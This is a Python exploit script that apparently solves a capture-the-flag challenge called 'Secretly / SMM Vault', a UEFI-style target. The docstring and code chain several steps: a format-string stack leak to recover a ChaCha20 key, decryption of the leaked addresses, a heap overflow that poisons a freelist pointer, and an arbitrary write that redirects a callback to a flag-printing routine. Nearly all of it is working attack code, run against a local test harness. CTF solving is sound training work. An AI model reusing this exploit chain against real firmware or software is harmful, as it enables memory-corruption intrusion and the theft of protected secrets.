#!/usr/bin/env python3
"""Secretly / SMM Vault -- full exploit.

Chain
-----
1. `cover name>` is used as the *format string* of AsciiSPrint() -> leak the
   frontend's stack, which still holds the 32-byte ChaCha20 key that was used
   to "seal" the classified directive.
2. Decrypt the printed "sealed directive".  Its plaintext is
   "SECRETLY" || cb0_value || &cb0, i.e. the runtime address of the benign
   callback and the address of the callback-table slot that gets called at the
   very end of main.  That defeats the (absent) need to guess addresses.
3. `dossier hex>` writes up to 0x48 bytes into a 0x40 buddy chunk -> the 8
   overflowing bytes land exactly on the freelist `next` pointer of the
   following free chunk, so the next-but-one allocation returns an arbitrary
   pointer.
4. `authorization seal hex>` writes 8 controlled bytes through that pointer
   (it accepts exactly 0x10 hex chars): aim it at &cb0 and overwrite cb0 with
   .data+0x5008's target, the unused "unseal + print" routine at image+0x2503
   (== cb0 + 0x1e).
5. main calls cb0 -> SMI command 3 is issued with the vault key the frontend
   fetched at boot, and the SMM vault hands back the flag.
"""
import re
import struct
import sys

from harness import Target

# --- image offsets recovered from BOOTX64.EFI -------------------------------
CB_BENIGN = 0x24E5   # .data+0x5000 -> "[-] Clearance denied." callback
CB_WIN = 0x2503      # .data+0x5008 -> unseal-and-print (never called)
WIN_DELTA = CB_WIN - CB_BENIGN   # 0x1e

CHUNK = 0x40         # buddy order-1 chunk size
MAGIC = b"SECRETLY"  # known plaintext prefix of the sealed directive


# --- ChaCha20 (RFC 8439) ---------------------------------------------------
def _rotl(v, n):
    return ((v << n) | (v >> (32 - n))) & 0xFFFFFFFF


def _qr(x, a, b, c, d):
    x[a] = (x[a] + x[b]) & 0xFFFFFFFF
    x[d] = _rotl(x[d] ^ x[a], 16)
    x[c] = (x[c] + x[d]) & 0xFFFFFFFF
    x[b] = _rotl(x[b] ^ x[c], 12)
    x[a] = (x[a] + x[b]) & 0xFFFFFFFF
    x[d] = _rotl(x[d] ^ x[a], 8)
    x[c] = (x[c] + x[d]) & 0xFFFFFFFF
    x[b] = _rotl(x[b] ^ x[c], 7)


def chacha20_block(key, counter, nonce):
    st = [0x61707865, 0x3320646E, 0x79622D32, 0x6B206574]
    st += list(struct.unpack("<8I", key))
    st += [counter]
    st += list(struct.unpack("<3I", nonce))
    w = list(st)
    for _ in range(10):
        _qr(w, 0, 4, 8, 12); _qr(w, 1, 5, 9, 13)
        _qr(w, 2, 6, 10, 14); _qr(w, 3, 7, 11, 15)
        _qr(w, 0, 5, 10, 15); _qr(w, 1, 6, 11, 12)
        _qr(w, 2, 7, 8, 13); _qr(w, 3, 4, 9, 14)
    return struct.pack("<16I", *[(w[i] + st[i]) & 0xFFFFFFFF for i in range(16)])


def chacha20(key, counter, nonce, data):
    out = bytearray()
    for off in range(0, len(data), 64):
        ks = chacha20_block(key, counter + off // 64, nonce)
        blk = data[off:off + 64]
        out += bytes(a ^ b for a, b in zip(blk, ks))
    return bytes(out)


# --- stage 1: leak ---------------------------------------------------------
FMT = "%lx|" * 15     # 60 chars, fits the 0x3f-byte cover-name buffer


def parse_slots(line):
    body = line.split("activity log:", 1)[1].strip()
    return [int(tok, 16) for tok in body.split("|") if re.fullmatch(r"[0-9A-Fa-f]+", tok)]


def crack_key(slots, nonce, ct):
    """Find the 4 consecutive leaked qwords that are the ChaCha20 key."""
    for i in range(len(slots) - 3):
        key = b"".join(struct.pack("<Q", slots[i + j]) for j in range(4))
        for counter in (0, 1):
            pt = chacha20(key, counter, nonce, ct)
            if pt.startswith(MAGIC):
                return key, counter, pt, i
    return None, None, None, None


def exploit(t, verbose=True):
    banner = t.read_until("cover name> ").decode("latin1")
    nonce = bytes.fromhex(re.search(r"sealed directive nonce: ([0-9a-f]+)", banner).group(1))
    ct = bytes.fromhex(re.search(r"sealed directive: ([0-9a-f]+)", banner).group(1))
    if verbose:
        print("[*] nonce   : %s" % nonce.hex())
        print("[*] sealed  : %s" % ct.hex())

    # 1. format-string leak of the stack
    t.sendline(FMT)
    out = t.read_until("dossier hex> ").decode("latin1")
    line = next(l for l in out.splitlines() if "activity log:" in l)
    slots = parse_slots(line)
    if verbose:
        print("[*] leaked %d stack slots" % len(slots))

    # 2. recover the sealing key and decrypt the directive
    key, counter, pt, idx = crack_key(slots, nonce, ct)
    if key is None:
        raise RuntimeError("ChaCha20 key not found in leak:\n  %s"
                           % "\n  ".join("%2d %016x" % (n, v) for n, v in enumerate(slots, 1)))
    cb0, pcb0 = struct.unpack("<QQ", pt[8:24])
    image = cb0 - CB_BENIGN
    win = image + CB_WIN
    arena = pcb0 - 0x50
    if verbose:
        print("[+] key     : %s (slots %d-%d, counter=%d)" % (key.hex(), idx + 1, idx + 4, counter))
        print("[+] plain   : %r" % pt)
        print("[+] cb0     : 0x%016x  -> image base 0x%016x" % (cb0, image))
        print("[+] &cb0    : 0x%016x  -> buddy arena 0x%016x" % (pcb0, arena))
        print("[+] win fn  : 0x%016x  (image+0x%x)" % (win, CB_WIN))

    # 3. heap overflow: 0x40 bytes of filler, then the freelist next pointer
    dossier = b"A" * CHUNK + struct.pack("<Q", pcb0)
    assert len(dossier) * 2 <= 0x90
    t.sendline(dossier.hex())
    t.read_until("authorization seal hex> ")

    # 4. arbitrary write through the poisoned allocation: cb0 = win
    t.sendline(struct.pack("<Q", win).hex())    # exactly 0x10 hex chars
    return t.drain(6).decode("latin1")


if __name__ == "__main__":
    flag = sys.argv[1].encode() if len(sys.argv) > 1 else b"FLAG{local_test_flag_0001}"
    t = Target(flag=flag, log="run/solve.log")
    try:
        print(exploit(t))
    finally:
        t.close()
